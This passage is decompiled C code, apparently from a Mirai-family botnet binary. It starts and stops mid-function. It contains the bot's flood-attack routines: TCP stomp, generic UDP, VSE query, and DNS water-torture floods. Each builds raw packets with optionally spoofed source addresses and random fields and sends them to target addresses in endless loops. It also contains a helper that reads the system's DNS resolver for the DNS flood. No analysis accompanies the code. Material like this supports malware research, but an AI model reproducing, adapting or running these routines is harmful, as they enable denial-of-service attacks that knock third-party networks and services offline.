          if (iVar19 == -1) {
            uVar22 = rand_next();
            *(undefined4 *)((int)__buf + 0xc) = uVar22;
          }
          if ((uVar8 & 0xffff) == 0xffff) {
            uVar6 = rand_next();
            *(undefined2 *)((int)__buf + 4) = uVar6;
          }
          if ((uVar9 & 0xffff) == 0xffff) {
            uVar6 = rand_next();
            *(undefined2 *)((int)__buf + 0x14) = uVar6;
          }
          if ((uVar10 & 0xffff) == 0xffff) {
            uVar6 = rand_next();
            *(undefined2 *)((int)__buf + 0x16) = uVar6;
          }
          if (uVar11 == 0xffff) {
            uVar22 = rand_next();
            *(undefined4 *)((int)__buf + 0x18) = uVar22;
          }
          if (iVar12 == 0xffff) {
            uVar22 = rand_next();
            *(undefined4 *)((int)__buf + 0x1c) = uVar22;
          }
          if (cVar5 != '\0') {
            rand_str((int)__buf + 0x28,uVar18);
          }
          *(undefined2 *)((int)__buf + 10) = 0;
          uVar6 = checksum_generic(__buf,0x14);
          *(undefined2 *)((int)__buf + 10) = uVar6;
          *(undefined2 *)((int)__buf + 0x24) = 0;
          uVar6 = checksum_tcpudp(__buf,(int)__buf + 0x14,(uVar13 & 0xff) << 8 | uVar13 >> 8 & 0xff,
                                  uVar18 + 0x14);
          *(undefined2 *)((int)__buf + 0x24) = uVar6;
          __addr = (sockaddr *)(local_30 * 0x18 + param_2);
          *(undefined2 *)__addr->sa_data = *(undefined2 *)((int)__buf + 0x16);
          sendto(__fd,__buf,uVar18 + 0x28,0x4000,__addr,0x10);
          local_30 = local_30 + 1;
        } while (local_30 < (int)param_1);
      } while( true );
    }
    close(__fd);
  }
  if (local_2c == *DAT_000151f4) {
    return;
  }
  __stack_chk_fail();
}

// Function: attack_tcp_stomp @ 000151f8

void attack_tcp_stomp(size_t param_1,int param_2,undefined4 param_3,undefined4 param_4)

{
  undefined2 uVar1;
  undefined4 uVar2;
  undefined1 uVar3;
  undefined1 uVar4;
  char cVar5;
  byte bVar6;
  byte bVar7;
  byte bVar8;
  byte bVar9;
  byte bVar10;
  byte bVar11;
  char cVar12;
  ushort uVar13;
  ushort uVar14;
  undefined2 uVar15;
  ushort uVar16;
  void *pvVar17;
  void *pvVar18;
  uint uVar19;
  int iVar20;
  int __fd;
  int iVar21;
  uint uVar22;
  time_t tVar23;
  time_t tVar24;
  undefined1 *puVar25;
  int iVar26;
  sockaddr *__addr;
  void *__buf;
  uint uVar27;
  uint __size;
  undefined1 *local_168;
  int local_154 [2];
  sockaddr local_14c;
  sockaddr sStack_13c;
  undefined1 auStack_12c [20];
  ushort local_118;
  byte local_10b;
  int local_2c;
  
  local_2c = *DAT_00015840;
  pvVar17 = calloc(param_1,0x10);
  pvVar18 = calloc(param_1,4);
  uVar3 = attack_get_opt_int(param_3,param_4,2,0);
  uVar13 = attack_get_opt_int(param_3,param_4,3,0xffff);
  uVar4 = attack_get_opt_int(param_3,param_4,4,0x40);
  cVar5 = attack_get_opt_int(param_3,param_4,5,1);
  uVar19 = attack_get_opt_int(param_3,param_4,7,0xffff);
  bVar6 = attack_get_opt_int(param_3,param_4,0xb,0);
  bVar7 = attack_get_opt_int(param_3,param_4,0xc,1);
  bVar8 = attack_get_opt_int(param_3,param_4,0xd,1);
  bVar9 = attack_get_opt_int(param_3,param_4,0xe,0);
  bVar10 = attack_get_opt_int(param_3,param_4,0xf,0);
  bVar11 = attack_get_opt_int(param_3,param_4,0x10,0);
  iVar20 = attack_get_opt_int(param_3,param_4,0,0x300);
  cVar12 = attack_get_opt_int(param_3,param_4,1);
  __fd = socket(2,3,6);
  if (__fd != -1) {
    local_154[0] = 1;
    iVar21 = setsockopt(__fd,0,3,local_154,4);
    if (iVar21 != -1) {
      local_154[0] = 0;
      if (param_1 != 0) {
        do {
          while (iVar21 = socket(2,1,0), iVar21 != -1) {
            uVar22 = fcntl(iVar21,3,0);
            fcntl(iVar21,4,uVar22 | 0x800);
            iVar26 = local_154[0] * 0x18 + param_2;
            local_14c.sa_family = 2;
            if (*(byte *)(iVar26 + 0x14) < 0x20) {
              uVar27 = *(uint *)(iVar26 + 0x10);
              uVar22 = rand_next();
              uVar22 = (uVar27 << 0x18 | (uVar27 >> 8 & 0xff) << 0x10 | (uVar27 >> 0x10 & 0xff) << 8
                       | uVar27 >> 0x18) +
                       (uVar22 >> *(sbyte *)(local_154[0] * 0x18 + param_2 + 0x14));
              local_14c.sa_data._2_4_ =
                   uVar22 * 0x1000000 | (uVar22 >> 8 & 0xff) << 0x10 | (uVar22 >> 0x10 & 0xff) << 8
                   | uVar22 >> 0x18;
            }
            else {
              local_14c.sa_data._2_4_ = *(uint *)(iVar26 + 0x10);
            }
            uVar16 = (ushort)((uVar19 & 0xff) << 8) | (ushort)(uVar19 >> 8) & 0xff;
            if ((uVar19 & 0xffff) == 0xffff) {
              uVar16 = rand_next();
            }
            local_14c.sa_data._0_2_ = uVar16;
            connect(iVar21,&local_14c,0x10);
            tVar23 = time((time_t *)0x0);
            do {
              local_154[1] = 0x10;
              uVar22 = recvfrom(__fd,auStack_12c,0x100,0x4000,&sStack_13c,
                                (socklen_t *)(local_154 + 1));
              uVar2 = local_14c.sa_data._2_4_;
              uVar15 = local_14c.sa_data._0_2_;
              iVar26 = local_154[0];
              if (uVar22 == 0xffffffff) goto LAB_0001554c;
              if (((sStack_13c.sa_data._2_4_ == local_14c.sa_data._2_4_) && (0x28 < uVar22)) &&
                 (local_118 == local_14c.sa_data._0_2_)) {
                if ((local_10b & 0x12) == 0x12) {
                  *(undefined4 *)((int)pvVar17 + local_154[0] * 0x10) = local_14c.sa_data._2_4_;
                  uVar22 = *(uint *)(local_168 + 8);
                  uVar27 = *(uint *)(local_168 + 4);
                  uVar22 = uVar22 << 0x18 | (uVar22 >> 8 & 0xff) << 0x10 |
                           (uVar22 >> 0x10 & 0xff) << 8 | uVar22 >> 0x18;
                  *(uint *)((int)pvVar17 + local_154[0] * 0x10 + 8) = uVar22;
                  uVar27 = uVar27 << 0x18 | (uVar27 >> 8 & 0xff) << 0x10 |
                           (uVar27 >> 0x10 & 0xff) << 8 | uVar27 >> 0x18;
                  uVar1 = *(undefined2 *)(local_168 + 2);
                  __size = iVar20 + 0x28;
                  *(undefined2 *)((int)pvVar17 + local_154[0] * 0x10 + 0xc) = uVar1;
                  *(undefined2 *)((int)pvVar17 + local_154[0] * 0x10 + 0xe) =
                       local_14c.sa_data._0_2_;
                  *(uint *)((int)pvVar17 + local_154[0] * 0x10 + 4) = uVar27;
                  puVar25 = (undefined1 *)malloc(__size);
                  *(undefined1 **)((int)pvVar18 + iVar26 * 4) = puVar25;
                  *puVar25 = 0x45;
                  uVar14 = uVar13 << 8 | uVar13 >> 8;
                  puVar25[1] = uVar3;
                  puVar25[8] = uVar4;
                  local_168 = puVar25 + 0x14;
                  *(uint *)(puVar25 + 0x18) = uVar22;
                  *(undefined2 *)(puVar25 + 0x14) = uVar1;
                  *(ushort *)(puVar25 + 2) =
                       (ushort)((__size & 0xff) << 8) | (ushort)(__size >> 8) & 0xff;
                  *(ushort *)(puVar25 + 0x20) = *(ushort *)(puVar25 + 0x20) & 0xee0f | 0x1180;
                  uVar16 = uVar14;
                  if (cVar5 != '\0') {
                    uVar16 = 0x40;
                  }
                  *(ushort *)(puVar25 + 4) = uVar14;
                  if (cVar5 != '\0') {
                    *(ushort *)(puVar25 + 6) = uVar16;
                  }
                  *(undefined4 *)(puVar25 + 0xc) = LOCAL_ADDR;
                  *(undefined4 *)(puVar25 + 0x10) = uVar2;
                  puVar25[9] = 6;
                  *(undefined2 *)(puVar25 + 0x16) = uVar15;
                  *(uint *)(puVar25 + 0x1c) = uVar27;
                  uVar15 = rand_next();
                  *(undefined2 *)(puVar25 + 0x22) = uVar15;
                  puVar25[0x21] =
                       bVar11 & 1 | (bVar10 & 1) << 1 | (bVar9 & 1) << 2 | (bVar8 & 1) << 3 |
                       (bVar7 & 1) << 4 | (bVar6 & 1) << 5 | puVar25[0x21] & 0xc0;
                  rand_str(puVar25 + 0x28,iVar20);
                  goto LAB_000156cc;
                }
                if ((local_10b & 5) != 0) break;
              }
              tVar24 = time((time_t *)0x0);
            } while (tVar24 - tVar23 < 0xb);
            close(iVar21);
          }
LAB_000156cc:
          local_154[0] = local_154[0] + 1;
        } while (local_154[0] < (int)param_1);
      }
      uVar19 = iVar20 + 0x14;
      do {
        do {
          local_154[0] = 0;
        } while (param_1 == 0);
        do {
          __buf = *(void **)((int)pvVar18 + local_154[0] * 4);
          if (uVar13 == 0xffff) {
            uVar15 = rand_next();
            *(undefined2 *)((int)__buf + 4) = uVar15;
          }
          if (cVar12 != '\0') {
            rand_str((int)__buf + 0x28,iVar20);
          }
          *(undefined2 *)((int)__buf + 10) = 0;
          uVar15 = checksum_generic(__buf,0x14);
          *(undefined2 *)((int)__buf + 10) = uVar15;
          *(undefined2 *)((int)__buf + 0x24) = 0;
          uVar22 = *(uint *)((int)pvVar17 + local_154[0] * 0x10 + 4);
          uVar27 = *(uint *)((int)pvVar17 + local_154[0] * 0x10 + 8);
          *(uint *)((int)__buf + 0x1c) = (uVar27 & 0xff) << 8 | uVar27 >> 8 & 0xff;
          *(uint *)((int)pvVar17 + local_154[0] * 0x10 + 4) = uVar22 + 1;
          *(uint *)((int)__buf + 0x18) = (uVar22 & 0xff) << 8 | uVar22 >> 8 & 0xff;
          uVar15 = checksum_tcpudp(__buf,(int)__buf + 0x14,(uVar19 & 0xff) << 8 | uVar19 >> 8 & 0xff
                                   ,uVar19);
          *(undefined2 *)((int)__buf + 0x24) = uVar15;
          __addr = (sockaddr *)(local_154[0] * 0x18 + param_2);
          *(undefined2 *)__addr->sa_data = *(undefined2 *)((int)__buf + 0x16);
          sendto(__fd,__buf,iVar20 + 0x28,0x4000,__addr,0x10);
          local_154[0] = local_154[0] + 1;
        } while (local_154[0] < (int)param_1);
      } while( true );
    }
    close(__fd);
  }
LAB_0001554c:
  if (local_2c == *DAT_00015840) {
    return;
  }
  __stack_chk_fail();
}

// Function: get_dns_resolver @ 00015844

void get_dns_resolver(undefined4 param_1,undefined4 param_2,undefined4 param_3)

{
  char *__file;
  int iVar1;
  ssize_t sVar2;
  undefined4 uVar3;
  in_addr_t iVar4;
  int iVar5;
  uint uVar6;
  byte *pbVar7;
  bool bVar8;
  char local_834 [32];
  byte abStack_814 [2048];
  int local_14;
  
  local_14 = *DAT_000159f8;
  table_unlock_val(0x1e,param_2,param_3,0);
  __file = (char *)table_retrieve_val(0x1e,0);
  iVar1 = open(__file,0);
  table_lock_val(0x1e);
  if (-1 < iVar1) {
    sVar2 = read(iVar1,abStack_814,0x800);
    close(iVar1);
    table_unlock_val(0x1f);
    uVar3 = table_retrieve_val(0x1f,0);
    iVar1 = util_stristr(abStack_814,sVar2,uVar3);
    table_lock_val(0x1f);
    if ((iVar1 != -1) && (iVar1 < sVar2)) {
      uVar6 = (uint)abStack_814[iVar1];
      iVar5 = iVar1;
      if (uVar6 == 9 || uVar6 == 0x20) {
        iVar5 = iVar1 + 1;
        if (iVar5 < sVar2) {
          pbVar7 = abStack_814 + iVar1;
          do {
            pbVar7 = pbVar7 + 1;
            uVar6 = (uint)*pbVar7;
            if (uVar6 != 9 && uVar6 != 0x20) goto LAB_0001590c;
            iVar5 = iVar5 + 1;
          } while (iVar5 != sVar2);
        }
      }
      else {
LAB_0001590c:
        pbVar7 = abStack_814 + iVar5;
        while( true ) {
          bVar8 = 0x2d < uVar6;
          if (uVar6 != 0x2e) {
            bVar8 = 8 < uVar6 - 0x30;
          }
          if ((bVar8 && (uVar6 != 0x2e && uVar6 - 0x30 != 9)) || (iVar5 == sVar2 + -1)) {
            util_memcpy(local_834,abStack_814 + iVar1,iVar5 - iVar1);
            local_834[iVar5 - iVar1] = '\0';
            iVar4 = inet_addr(local_834);
            goto LAB_000159d0;
          }
          iVar5 = iVar5 + 1;
          if (sVar2 <= iVar5) break;
          pbVar7 = pbVar7 + 1;
          uVar6 = (uint)*pbVar7;
        }
      }
    }
  }
  uVar6 = rand_next();
  uVar6 = (uVar6 & 3) - 1;
  if (uVar6 < 3) {
    iVar4 = *(in_addr_t *)(&CSWTCH_100 + uVar6 * 4);
  }
  else {
    iVar4 = 0x8080808;
  }
LAB_000159d0:
  if (local_14 != *DAT_000159f8) {
    __stack_chk_fail(iVar4);
  }
  return;
}

// Function: attack_udp_generic @ 000159fc

void attack_udp_generic(size_t param_1,int param_2,undefined4 param_3,undefined4 param_4)

{
  ushort uVar1;
  size_t sVar2;
  undefined1 uVar3;
  undefined1 uVar4;
  char cVar5;
  char cVar6;
  undefined2 uVar7;
  void *pvVar8;
  uint uVar9;
  uint uVar10;
  uint uVar11;
  uint uVar12;
  int iVar13;
  int __fd;
  int iVar14;
  undefined1 *puVar15;
  undefined4 uVar16;
  uint uVar17;
  uint uVar18;
  uint uVar19;
  uint uVar20;
  sockaddr *__addr;
  void *__buf;
  undefined4 *puVar21;
  size_t local_54;
  size_t local_30;
  int local_2c;
  
  local_2c = *DAT_00015f08;
  pvVar8 = calloc(param_1,4);
  uVar3 = attack_get_opt_int(param_3,param_4,2,0);
  uVar9 = attack_get_opt_int(param_3,param_4,3,0xffff);
  uVar4 = attack_get_opt_int(param_3,param_4,4,0x40);
  cVar5 = attack_get_opt_int(param_3,param_4,5,0);
  uVar10 = attack_get_opt_int(param_3,param_4,6,0xffff);
  uVar11 = attack_get_opt_int(param_3,param_4,7,0xffff);
  uVar12 = attack_get_opt_int(param_3,param_4,0,0x200);
  cVar6 = attack_get_opt_int(param_3,param_4,1);
  iVar13 = attack_get_opt_int(param_3,param_4,0x19,LOCAL_ADDR);
  __fd = socket(2,3,0x11);
  if (__fd != -1) {
    local_30 = 1;
    iVar14 = setsockopt(__fd,0,3,&local_30,4);
    if (iVar14 != -1) {
      uVar20 = 0x5b4;
      if ((uVar12 & 0xffff) < 0x5b4) {
        uVar20 = uVar12 & 0xffff;
      }
      local_30 = 0;
      if (param_1 != 0) {
        uVar12 = (uVar20 + 0x1c & 0xff) << 8 | uVar20 + 0x1c >> 8 & 0xff;
        uVar17 = (uVar10 & 0xff) << 8 | (uVar10 & 0xffff) >> 8;
        uVar18 = (uVar9 & 0xff) << 8 | (uVar9 & 0xffff) >> 8;
        uVar19 = (uVar11 & 0xff) << 8 | (uVar11 & 0xffff) >> 8;
        uVar1 = (ushort)((uVar20 + 8 & 0xff) << 8) | (ushort)(uVar20 + 8 >> 8) & 0xff;
        if (cVar5 == '\0') {
          puVar21 = (undefined4 *)((int)pvVar8 + -4);
          iVar14 = param_2;
          do {
            sVar2 = local_30;
            puVar15 = (undefined1 *)calloc(0x5e6,1);
            *puVar15 = 0x45;
            local_30 = sVar2 + 1;
            uVar16 = *(undefined4 *)(iVar14 + 0x10);
            iVar14 = iVar14 + 0x18;
            puVar15[8] = uVar4;
            *(undefined4 *)(puVar15 + 0x10) = uVar16;
            puVar21 = puVar21 + 1;
            *puVar21 = puVar15;
            puVar15[1] = uVar3;
            *(uint *)(puVar15 + 2) = uVar12 | uVar18 << 0x10;
            *(int *)(puVar15 + 0xc) = iVar13;
            *(uint *)(puVar15 + 0x14) = uVar17 | uVar19 << 0x10;
            *(ushort *)(puVar15 + 0x18) = uVar1;
            puVar15[9] = 0x11;
          } while (local_30 != param_1);
        }
        else {
          puVar21 = (undefined4 *)((int)pvVar8 + -4);
          iVar14 = param_2;
          do {
            sVar2 = local_30;
            puVar15 = (undefined1 *)calloc(0x5e6,1);
            puVar15[1] = uVar3;
            local_30 = sVar2 + 1;
            puVar15[8] = uVar4;
            *(int *)(puVar15 + 0xc) = iVar13;
            uVar16 = *(undefined4 *)(iVar14 + 0x10);
            *(short *)(puVar15 + 0x14) = (short)uVar17;
            *(undefined4 *)(puVar15 + 0x10) = uVar16;
            puVar21 = puVar21 + 1;
            *puVar21 = puVar15;
            *(undefined2 *)(puVar15 + 6) = 0x40;
            *puVar15 = 0x45;
            *(short *)(puVar15 + 2) = (short)uVar12;
            *(short *)(puVar15 + 4) = (short)uVar18;
            *(short *)(puVar15 + 0x16) = (short)uVar19;
            *(ushort *)(puVar15 + 0x18) = uVar1;
            puVar15[9] = 0x11;
            iVar14 = iVar14 + 0x18;
          } while (local_30 != param_1);
        }
      }
      local_54 = uVar20 + 0x1c;
      do {
        do {
          local_30 = 0;
        } while (param_1 == 0);
        do {
          iVar14 = local_30 * 0x18 + param_2;
          __buf = *(void **)((int)pvVar8 + local_30 * 4);
          if (*(byte *)(iVar14 + 0x14) < 0x20) {
            uVar17 = *(uint *)(iVar14 + 0x10);
            uVar12 = rand_next();
            uVar12 = (uVar17 << 0x18 | (uVar17 >> 8 & 0xff) << 0x10 | (uVar17 >> 0x10 & 0xff) << 8 |
                     uVar17 >> 0x18) + (uVar12 >> (uint)*(byte *)(local_30 * 0x18 + param_2 + 0x14))
            ;
            *(uint *)((int)__buf + 0x10) =
                 uVar12 * 0x1000000 | (uVar12 >> 8 & 0xff) << 0x10 | (uVar12 >> 0x10 & 0xff) << 8 |
                 uVar12 >> 0x18;
          }
          if (iVar13 == -1) {
            uVar16 = rand_next();
            *(undefined4 *)((int)__buf + 0xc) = uVar16;
          }
          if ((uVar9 & 0xffff) == 0xffff) {
            uVar7 = rand_next();
            *(undefined2 *)((int)__buf + 4) = uVar7;
          }
          if ((uVar10 & 0xffff) == 0xffff) {
            uVar7 = rand_next();
            *(undefined2 *)((int)__buf + 0x14) = uVar7;
          }
          if ((uVar11 & 0xffff) == 0xffff) {
            uVar7 = rand_next();
            *(undefined2 *)((int)__buf + 0x16) = uVar7;
          }
          if (cVar6 != '\0') {
            rand_str((int)__buf + 0x1c,uVar20);
          }
          *(undefined2 *)((int)__buf + 10) = 0;
          uVar7 = checksum_generic(__buf,0x14);
          *(undefined2 *)((int)__buf + 10) = uVar7;
          *(undefined2 *)((int)__buf + 0x1a) = 0;
          uVar7 = checksum_tcpudp(__buf,(int)__buf + 0x14,*(undefined2 *)((int)__buf + 0x18),
                                  uVar20 + 8);
          *(undefined2 *)((int)__buf + 0x1a) = uVar7;
          __addr = (sockaddr *)(local_30 * 0x18 + param_2);
          *(undefined2 *)__addr->sa_data = *(undefined2 *)((int)__buf + 0x16);
          sendto(__fd,__buf,local_54,0x4000,__addr,0x10);
          local_30 = local_30 + 1;
        } while ((int)local_30 < (int)param_1);
      } while( true );
    }
    close(__fd);
  }
  if (local_2c == *DAT_00015f08) {
    return;
  }
  __stack_chk_fail();
}

// Function: attack_udp_vse @ 00015f0c

void attack_udp_vse(size_t param_1,int param_2,undefined4 param_3,undefined4 param_4)

{
  ushort uVar1;
  undefined1 uVar2;
  undefined1 uVar3;
  char cVar4;
  ushort uVar5;
  undefined2 uVar6;
  void *pvVar7;
  uint uVar8;
  uint uVar9;
  undefined4 uVar10;
  int __fd;
  int iVar11;
  undefined1 *puVar12;
  uint uVar13;
  uint uVar14;
  uint uVar15;
  sockaddr *__addr;
  void *__buf;
  uint uVar16;
  int local_34;
  uint local_30;
  int local_2c;
  
  local_2c = *DAT_000163a4;
  pvVar7 = calloc(param_1,4);
  uVar2 = attack_get_opt_int(param_3,param_4,2,0);
  uVar5 = attack_get_opt_int(param_3,param_4,3,0xffff);
  uVar3 = attack_get_opt_int(param_3,param_4,4,0x40);
  cVar4 = attack_get_opt_int(param_3,param_4,5,0);
  uVar8 = attack_get_opt_int(param_3,param_4,6,0xffff);
  uVar9 = attack_get_opt_int(param_3,param_4,7,0x6987);
  table_unlock_val(0x1d);
  uVar10 = table_retrieve_val(0x1d,&local_30);
  __fd = socket(2,3,0x11);
  if (__fd != -1) {
    local_34 = 1;
    iVar11 = setsockopt(__fd,0,3,&local_34,4);
    if (iVar11 != -1) {
      local_34 = 0;
      if (param_1 != 0) {
        uVar14 = (uVar8 & 0xff) << 8 | (uVar8 & 0xffff) >> 8;
        uVar15 = (uVar9 & 0xff) << 8 | (uVar9 & 0xffff) >> 8;
        uVar1 = uVar5 << 8 | uVar5 >> 8;
        if (cVar4 == '\0') {
          do {
            iVar11 = local_34;
            puVar12 = (undefined1 *)calloc(0x80,1);
            puVar12[1] = uVar2;
            *(undefined1 **)((int)pvVar7 + iVar11 * 4) = puVar12;
            *puVar12 = 0x45;
            puVar12[8] = uVar3;
            *(undefined4 *)(puVar12 + 0xc) = LOCAL_ADDR;
            *(ushort *)(puVar12 + 4) = uVar1;
            *(undefined4 *)(puVar12 + 0x10) = *(undefined4 *)(iVar11 * 0x18 + param_2 + 0x10);
            *(uint *)(puVar12 + 0x14) = uVar14 | uVar15 << 0x10;
            uVar16 = (local_30 & 0xffff) + 0x20;
            uVar13 = (local_30 & 0xffff) + 0xc;
            *(ushort *)(puVar12 + 2) = (ushort)((uVar16 & 0xff) << 8) | (ushort)(uVar16 >> 8) & 0xff
            ;
            *(ushort *)(puVar12 + 0x18) =
                 (ushort)((uVar13 & 0xff) << 8) | (ushort)(uVar13 >> 8) & 0xff;
            puVar12[9] = 0x11;
            *(undefined4 *)(puVar12 + 0x1c) = 0xffffffff;
            util_memcpy(puVar12 + 0x20,uVar10);
            local_34 = local_34 + 1;
          } while (local_34 < (int)param_1);
        }
        else {
          do {
            iVar11 = local_34;
            puVar12 = (undefined1 *)calloc(0x80,1);
            *(ushort *)(puVar12 + 4) = uVar1;
            *(undefined1 **)((int)pvVar7 + iVar11 * 4) = puVar12;
            *puVar12 = 0x45;
            puVar12[1] = uVar2;
            *(short *)(puVar12 + 0x14) = (short)uVar14;
            *(undefined4 *)(puVar12 + 0xc) = LOCAL_ADDR;
            puVar12[8] = uVar3;
            *(undefined4 *)(puVar12 + 0x10) = *(undefined4 *)(iVar11 * 0x18 + param_2 + 0x10);
            *(short *)(puVar12 + 0x16) = (short)uVar15;
            uVar16 = (local_30 & 0xffff) + 0x20;
            uVar13 = (local_30 & 0xffff) + 0xc;
            *(ushort *)(puVar12 + 2) = (ushort)((uVar16 & 0xff) << 8) | (ushort)(uVar16 >> 8) & 0xff
            ;
            *(ushort *)(puVar12 + 0x18) =
                 (ushort)((uVar13 & 0xff) << 8) | (ushort)(uVar13 >> 8) & 0xff;
            *(undefined2 *)(puVar12 + 6) = 0x40;
            puVar12[9] = 0x11;
            *(undefined4 *)(puVar12 + 0x1c) = 0xffffffff;
            util_memcpy(puVar12 + 0x20,uVar10);
            local_34 = local_34 + 1;
          } while (local_34 < (int)param_1);
        }
      }
      do {
        do {
          local_34 = 0;
        } while (param_1 == 0);
        do {
          __buf = *(void **)((int)pvVar7 + local_34 * 4);
          iVar11 = local_34 * 0x18 + param_2;
          if (*(byte *)(iVar11 + 0x14) < 0x20) {
            uVar15 = *(uint *)(iVar11 + 0x10);
            uVar14 = rand_next();
            uVar14 = (uVar15 << 0x18 | (uVar15 >> 8 & 0xff) << 0x10 | (uVar15 >> 0x10 & 0xff) << 8 |
                     uVar15 >> 0x18) + (uVar14 >> (uint)*(byte *)(local_34 * 0x18 + param_2 + 0x14))
            ;
            *(uint *)((int)__buf + 0x10) =
                 uVar14 * 0x1000000 | (uVar14 >> 8 & 0xff) << 0x10 | (uVar14 >> 0x10 & 0xff) << 8 |
                 uVar14 >> 0x18;
          }
          if (uVar5 == 0xffff) {
            uVar6 = rand_next();
            *(undefined2 *)((int)__buf + 4) = uVar6;
          }
          if ((uVar8 & 0xffff) == 0xffff) {
            uVar6 = rand_next();
            *(undefined2 *)((int)__buf + 0x14) = uVar6;
          }
          if ((uVar9 & 0xffff) == 0xffff) {
            uVar6 = rand_next();
            *(undefined2 *)((int)__buf + 0x16) = uVar6;
          }
          *(undefined2 *)((int)__buf + 10) = 0;
          uVar6 = checksum_generic(__buf,0x14);
          *(undefined2 *)((int)__buf + 10) = uVar6;
          *(undefined2 *)((int)__buf + 0x1a) = 0;
          uVar6 = checksum_tcpudp(__buf,(int)__buf + 0x14,*(undefined2 *)((int)__buf + 0x18),
                                  local_30 + 0xc);
          *(undefined2 *)((int)__buf + 0x1a) = uVar6;
          __addr = (sockaddr *)(local_34 * 0x18 + param_2);
          *(undefined2 *)__addr->sa_data = *(undefined2 *)((int)__buf + 0x16);
          sendto(__fd,__buf,local_30 + 0x20,0x4000,__addr,0x10);
          local_34 = local_34 + 1;
        } while (local_34 < (int)param_1);
      } while( true );
    }
    close(__fd);
  }
  if (local_2c == *DAT_000163a4) {
    return;
  }
  __stack_chk_fail();
}

// Function: attack_udp_dns @ 000163a8

void attack_udp_dns(size_t param_1,int param_2,undefined4 param_3,undefined4 param_4)

{
  undefined1 uVar1;
  undefined1 uVar2;
  char cVar3;
  byte bVar4;
  ushort uVar5;
  ushort uVar6;
  ushort uVar7;
  ushort uVar8;
  undefined2 uVar9;
  void *pvVar10;
  int iVar11;
  undefined4 uVar12;
  int __fd;
  int iVar13;
  undefined1 *puVar14;
  uint uVar15;
  char *pcVar16;
  char cVar17;
  uint uVar18;
  sockaddr *__addr;
  void *__buf;
  char *pcVar19;
  uint uVar20;
  char *pcVar21;
  char *pcVar22;
  int local_34;
  int local_30;
  int local_2c;
  
  local_2c = *DAT_000168c4;
  pvVar10 = calloc(param_1,4);
  uVar1 = attack_get_opt_int(param_3,param_4,2,0);
  uVar5 = attack_get_opt_int(param_3,param_4,3,0xffff);
  uVar2 = attack_get_opt_int(param_3,param_4,4,0x40);
  cVar3 = attack_get_opt_int(param_3,param_4,5,0);
  uVar6 = attack_get_opt_int(param_3,param_4,6,0xffff);
  uVar7 = attack_get_opt_int(param_3,param_4,7,0x35);
  uVar8 = attack_get_opt_int(param_3,param_4,9,0xffff);
  bVar4 = attack_get_opt_int(param_3,param_4,0,0xc);
  iVar11 = attack_get_opt_str(param_3,param_4,8,0);
  uVar12 = get_dns_resolver();
  if (iVar11 != 0) {
    local_34 = util_strlen(iVar11);
    __fd = socket(2,3,0x11);
    if (__fd != -1) {
      local_30 = 1;
      iVar13 = setsockopt(__fd,0,3,&local_30,4);
      if (iVar13 != -1) {
        uVar20 = (uint)bVar4;
        local_30 = 0;
        if (param_1 != 0) {
          uVar18 = local_34 + uVar20 & 0xffff;
          uVar15 = uVar18 + 0x1b;
          uVar18 = uVar18 + 0x2f;
          do {
            iVar13 = local_30;
            puVar14 = (undefined1 *)calloc(600,1);
            pcVar19 = puVar14 + uVar20 + 0x29;
            puVar14[0x28] = bVar4;
            *(undefined1 **)((int)pvVar10 + iVar13 * 4) = puVar14;
            pcVar21 = pcVar19 + 1;
            puVar14[1] = uVar1;
            *(ushort *)(puVar14 + 2) = (ushort)((uVar18 & 0xff) << 8) | (ushort)(uVar18 >> 8) & 0xff
            ;
            *(ushort *)(puVar14 + 4) = uVar5 << 8 | uVar5 >> 8;
            puVar14[8] = uVar2;
            *puVar14 = 0x45;
            if (cVar3 != '\0') {
              *(undefined2 *)(puVar14 + 6) = 0x40;
            }
            *(undefined4 *)(puVar14 + 0x10) = uVar12;
            *(ushort *)(puVar14 + 0x14) = uVar6 << 8 | uVar6 >> 8;
            *(ushort *)(puVar14 + 0x16) = uVar7 << 8 | uVar7 >> 8;
            *(ushort *)(puVar14 + 0x18) =
                 (ushort)((uVar15 & 0xff) << 8) | (ushort)(uVar15 >> 8) & 0xff;
            *(ushort *)(puVar14 + 0x1c) = uVar8 << 8 | uVar8 >> 8;
            *(undefined2 *)(puVar14 + 0x1e) = 1;
            *(undefined4 *)(puVar14 + 0xc) = LOCAL_ADDR;
            puVar14[9] = 0x11;
            *(undefined2 *)(puVar14 + 0x20) = 0x100;
            util_memcpy(pcVar21,iVar11,local_34 + 1);
            pcVar22 = pcVar19;
            if (local_34 < 1) {
              cVar17 = '\0';
            }
            else {
              cVar17 = '\0';
              pcVar16 = (char *)(iVar11 + -1);
              do {
                pcVar16 = pcVar16 + 1;
                if (*pcVar16 == '.') {
                  *pcVar22 = cVar17;
                  cVar17 = '\0';
                  pcVar22 = pcVar21;
                }
                else {
                  cVar17 = cVar17 + '\x01';
                }
                pcVar21 = pcVar21 + 1;
              } while (pcVar16 != (char *)(iVar11 + -1) + local_34);
            }
            *pcVar22 = cVar17;
            local_30 = local_30 + 1;
            pcVar19 = pcVar19 + local_34 + 2;
            pcVar19[0] = '\0';
            pcVar19[1] = '\x01';
            pcVar19[2] = '\0';
            pcVar19[3] = '\x01';
          } while (local_30 < (int)param_1);
        }
        local_34 = local_34 + uVar20;
        do {
          do {
            local_30 = 0;
          } while (param_1 == 0);
          do {
            __buf = *(void **)((int)pvVar10 + local_30 * 4);
            if (uVar5 == 0xffff) {
              uVar9 = rand_next();
              *(undefined2 *)((int)__buf + 4) = uVar9;
            }
            if (uVar6 == 0xffff) {
              uVar9 = rand_next();
              *(undefined2 *)((int)__buf + 0x14) = uVar9;
            }
            if (uVar7 == 0xffff) {
              uVar9 = rand_next();
              *(undefined2 *)((int)__buf + 0x16) = uVar9;
            }
            if (uVar8 == 0xffff) {
              uVar9 = rand_next();
              *(undefined2 *)((int)__buf + 0x1c) = uVar9;
            }
            rand_alphastr((int)__buf + 0x29,uVar20);
            *(undefined2 *)((int)__buf + 10) = 0;
            uVar9 = checksum_generic(__buf,0x14);
            *(undefined2 *)((int)__buf + 10) = uVar9;
            *(undefined2 *)((int)__buf + 0x1a) = 0;
            uVar9 = checksum_tcpudp(__buf,(int)__buf + 0x14,*(undefined2 *)((int)__buf + 0x18),
                                    local_34 + 0x1b);
            *(undefined2 *)((int)__buf + 0x1a) = uVar9;
            __addr = (sockaddr *)(local_30 * 0x18 + param_2);
            *(undefined4 *)(__addr->sa_data + 2) = uVar12;
            *(undefined2 *)__addr->sa_data = *(undefined2 *)((int)__buf + 0x16);
            sendto(__fd,__buf,local_34 + 0x2f,0x4000,__addr,0x10);
            local_30 = local_30 + 1;
          } while (local_30 < (int)param_1);
        } while( true );
      }
      close(__fd);
    }
  }
